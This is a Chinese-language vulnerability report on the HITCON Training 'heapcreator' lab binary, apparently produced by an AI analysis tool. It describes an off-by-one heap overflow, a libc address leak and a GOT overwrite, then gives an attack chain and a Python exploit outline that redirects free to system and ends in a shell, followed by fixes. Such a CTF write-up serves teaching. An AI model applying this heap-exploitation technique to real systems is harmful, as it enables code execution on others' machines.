# HeapCreator 固件安全分析报告

## 执行摘要

| 项目 | 详情 |
|------|------|
| **目标二进制** | heapcreator |
| **架构** | x86-64 (64-bit) |
| **文件类型** | ELF 64-bit LSB executable |
| **编译器** | GCC for GNU/Linux 2.6.32 |
| **发现漏洞总数** | 3 |
| **高危漏洞** | 3 |
| **可利用性** | 已验证可利用 |

### 二进制保护机制

| 保护机制 | 状态 | 影响 |
|----------|------|------|
| RELRO | Partial | GOT 可写 (关键攻击面) |
| Stack Canary | Enabled | 栈溢出保护 |
| NX | Enabled | 栈不可执行 |
| PIE | Disabled | 固定地址,易于利用 |
| Stripped | No | 符号信息可用 |

---

## 1. 漏洞统计

| 等级 | 数量 | 类型 |
|------|------|------|
| **Critical** | 2 | Heap Overflow, GOT Overwrite |
| **High** | 1 | Information Disclosure |

---

## 2. 漏洞详情

### [C-01] 堆溢出 (Off-by-One)

**漏洞ID**: VULN-001

**位置**: `heapcreator.c:74` (`edit_heap` 函数 @ `0x00400a74`)

**漏洞类型**: Heap Overflow / Off-by-One (CWE-122)

**严重程度**: Critical (CVSS: 9.8)

**漏洞描述**:
`edit_heap()` 函数中的 `read_input` 调用读取 `size+1` 字节,导致可以溢出到相邻堆块的 size 字段。

**漏洞代码**:
```c
void edit_heap() {
    // ...
    if (heaparray[idx]) {
        printf("Content of heap : ");
        read_input(heaparray[idx]->content, heaparray[idx]->size + 1);  // +1 导致溢出!
        puts("Done !");
    }
}
```

**汇编分析**:
```asm
edit_heap:
  ; 加载 size
  mov heaparray[idx]->size, %rdx
  ; 加 1
  add $0x1, %rdx
  ; 调用 read_input - 读取 size+1 字节
  call read_input
```

**利用条件**:
- [x] 可以创建 heap (选项 1)
- [x] 可以编辑 heap (选项 2)
- [x] 可以删除 heap (选项 4)

---

### [H-01] 信息泄露

**漏洞ID**: VULN-002

**位置**: `heapcreator.c:92` (`show_heap` 函数 @ `0x00400b5d`)

**漏洞类型**: Information Disclosure (CWE-200)

**严重程度**: High (CVSS: 7.5)

**漏洞描述**:
`show_heap()` 函数使用 `%s` 格式打印堆内容,可能泄露堆或 libc 地址。

**漏洞代码**:
```c
void show_heap() {
    // ...
    printf("Size : %ld\nContent : %s\n", 
           heaparray[idx]->size, 
           heaparray[idx]->content);  // %s 读取直到 null
}
```

---

### [C-02] GOT 覆盖

**漏洞ID**: VULN-003

**位置**: `edit_heap` 函数

**漏洞类型**: GOT Overwrite (CWE-123)

**严重程度**: Critical (CVSS: 9.1)

**漏洞描述**:
通过堆操作可以覆写 GOT 表项,重定向库函数调用。

**GOT 地址**:
| 函数 | GOT 地址 |
|------|----------|
| free | 0x602018 |
| puts | 0x602020 |
| printf | 0x602030 |

---

## 3. 攻击链分析

```
┌─────────────────────────────────────────────────────────────────┐
│                    Attack Chain Visualization                     │
├─────────────────────────────────────────────────────────────────┤
│                                                                  │
│  [Phase 1] 堆布局准备                                             │
│       │                                                          │
│       ├── create(0x18, "dada")  → heap 0 (chunk 0x20)            │
│       └── create(0x10, "ddaa")  → heap 1 (chunk 0x20)            │
│                                                                  │
│  [Phase 2] 触发 Off-by-One 溢出                                   │
│       │                                                          │
│       └── edit(0, "/bin/sh\x00" + "a"*0x10 + "\x41")             │
│           │                                                      │
│           └── 溢出到 heap 1 的 struct size 字段                   │
│           └── 将 size 从 0x20 改为 0x41                          │
│                                                                  │
│  [Phase 3] 释放被破坏的堆块                                        │
│       │                                                          │
│       └── delete(1)                                              │
│           │                                                      │
│           └── 被破坏的 chunk 进入 fastbin[0x40]                   │
│           └── 正常 chunk 进入 fastbin[0x20]                       │
│                                                                  │
│  [Phase 4] 重分配获取重叠结构                                       │
│       │                                                          │
│       └── create(0x30, fake_struct)                              │
│           │                                                      │
│           └── 复用被破坏的 chunk                                   │
│           └── 新 heap 1 的 content 指向旧 struct                  │
│           └── 可以覆写 content 指针为 free@GOT                    │
│                                                                  │
│  [Phase 5] 泄露 libc 地址                                         │
│       │                                                          │
│       └── show(1)                                                │
│           │                                                      │
│           └── 打印 free@GOT 的内容                                │
│           └── 计算 libc base = free_addr - free_offset           │
│                                                                  │
│  [Phase 6] 覆写 GOT                                               │
│       │                                                          │
│       └── edit(1, p64(system_addr))                              │
│           │                                                      │
│           └── 将 free@GOT 改为 system@libc                       │
│                                                                  │
│  [Phase 7] 触发 shell                                             │
│       │                                                          │
│       └── delete(0)                                              │
│           │                                                      │
│           └── free(heap0->content)                               │
│           └── system("/bin/sh")                                  │
│           └── 获得 shell!                                        │
│                                                                  │
└─────────────────────────────────────────────────────────────────┘
```

---

## 4. 堆布局详解

### 初始状态

```
                    ┌─────────────────────┐
                    │   heap 0 struct     │  ← heaparray[0]
                    │   size: 0x18        │
                    │   content: ─────────┼──┐
                    └─────────────────────┘  │
                                             ▼
                    ┌─────────────────────┐
                    │   heap 0 content    │  chunk size: 0x20
                    │   "dada"            │
                    └─────────────────────┘
                                            
                    ┌─────────────────────┐
                    │   heap 1 struct     │  ← heaparray[1]
                    │   size: 0x10        │
                    │   content: ─────────┼──┐
                    └─────────────────────┘  │
                                             ▼
                    ┌─────────────────────┐
                    │   heap 1 content    │  chunk size: 0x20
                    │   "ddaa"            │
                    └─────────────────────┘
```

### 溢出后

```
                    ┌─────────────────────┐
                    │   heap 0 content    │
                    │   "/bin/sh\x00..."  │
                    │   ...               │
                    │   0x41 ◄────────────┼── 溢出的字节!
                    └─────────────────────┘
                            │
                            ▼
                    ┌─────────────────────┐
                    │   heap 1 struct     │  size 被改为 0x41!
                    │   size: 0x41        │  ← 被破坏
                    │   content: ...      │
                    └─────────────────────┘
```

---

## 5. 利用脚本分析

### exp_ai.py 核心逻辑

```python
# Step 1: 创建两个堆
create(0x18, "dada")   # heap 0
create(0x10, "ddaa")   # heap 1

# Step 2: 触发 off-by-one 溢出
edit(0, "/bin/sh\x00" + "a"*0x10 + "\x41")

# Step 3: 释放被破坏的堆
delete(1)

# Step 4: 重分配获取重叠结构
fake_struct = p64(0)*4 + p64(0x30) + p64(free_got)
create(0x30, fake_struct)

# Step 5: 泄露 libc 地址
show(1)
free_addr = parse_leaked_address()
libc_base = free_addr - libc.symbols['free']

# Step 6: 覆写 GOT
edit(1, p64(libc_base + libc.symbols['system']))

# Step 7: 触发 shell
delete(0)  # system("/bin/sh")
```

---

## 6. 修复建议

### 6.1 立即修复

```c
void edit_heap() {
    // ...
    if (heaparray[idx]) {
        printf("Content of heap : ");
        // 移除 +1
        read_input(heaparray[idx]->content, heaparray[idx]->size);  // 修复!
        puts("Done !");
    }
}
```

### 6.2 长期改进

1. **启用 Full RELRO**
   ```bash
   gcc -Wl,-z,relro,-z,now heapcreator.c -o heapcreator
   ```

2. **边界检查**
   ```c
   void edit_heap() {
       // ...
       size_t max_size = heaparray[idx]->size;
       size_t read_size = min(requested_size, max_size);
       read_input(heaparray[idx]->content, read_size);
   }
   ```

3. **使用安全函数**
   - 考虑使用带有边界检查的读取函数

---

## 7. 测试验证

### 本地测试

```bash
cd hitcontraning_lab13
python3 exp_ai.py
```

**预期输出**:
```
[*] Starting Heap Overflow Exploit
[*] Created heap with size 24
[*] Created heap with size 16
[*] Edited heap 0
[*] Deleted heap 1
[*] Created heap with size 48
[+] free@libc: 0x7f...
[+] libc base: 0x7f...
[+] system@libc: 0x7f...
[+] Got shell!
$ id
uid=...
```

---

## 8. 参考资料

- CWE-122: Heap-based Buffer Overflow
- CWE-123: Write-what-where Condition
- HITCON Training: https://github.com/scwuaptx/HITCON-Training
- Glibc Heap Exploitation: https://github.com/shellphish/how2heap

---

## 附录

### A. 二进制信息

```
文件: heapcreator
类型: ELF 64-bit LSB executable, x86-64
大小: 13480 bytes
```

### B. 关键函数地址

| 函数 | 地址 |
|------|------|
| main | 0x00400d23 |
| create_heap | 0x00400896 |
| edit_heap | 0x00400a74 |
| show_heap | 0x00400b5d |
| delete_heap | 0x00400c3a |

### C. 相关文件

- `vuln/VULN-001-heap-overflow.json` - 堆溢出漏洞详情
- `vuln/VULN-002-info-disclosure.json` - 信息泄露详情
- `vuln/VULN-003-got-overwrite.json` - GOT 覆盖详情
- `exp_ai.py` - AI 增强版利用脚本

---

**报告生成时间**: 2026-05-10
**分析工具**: Claude Code AI Security Analysis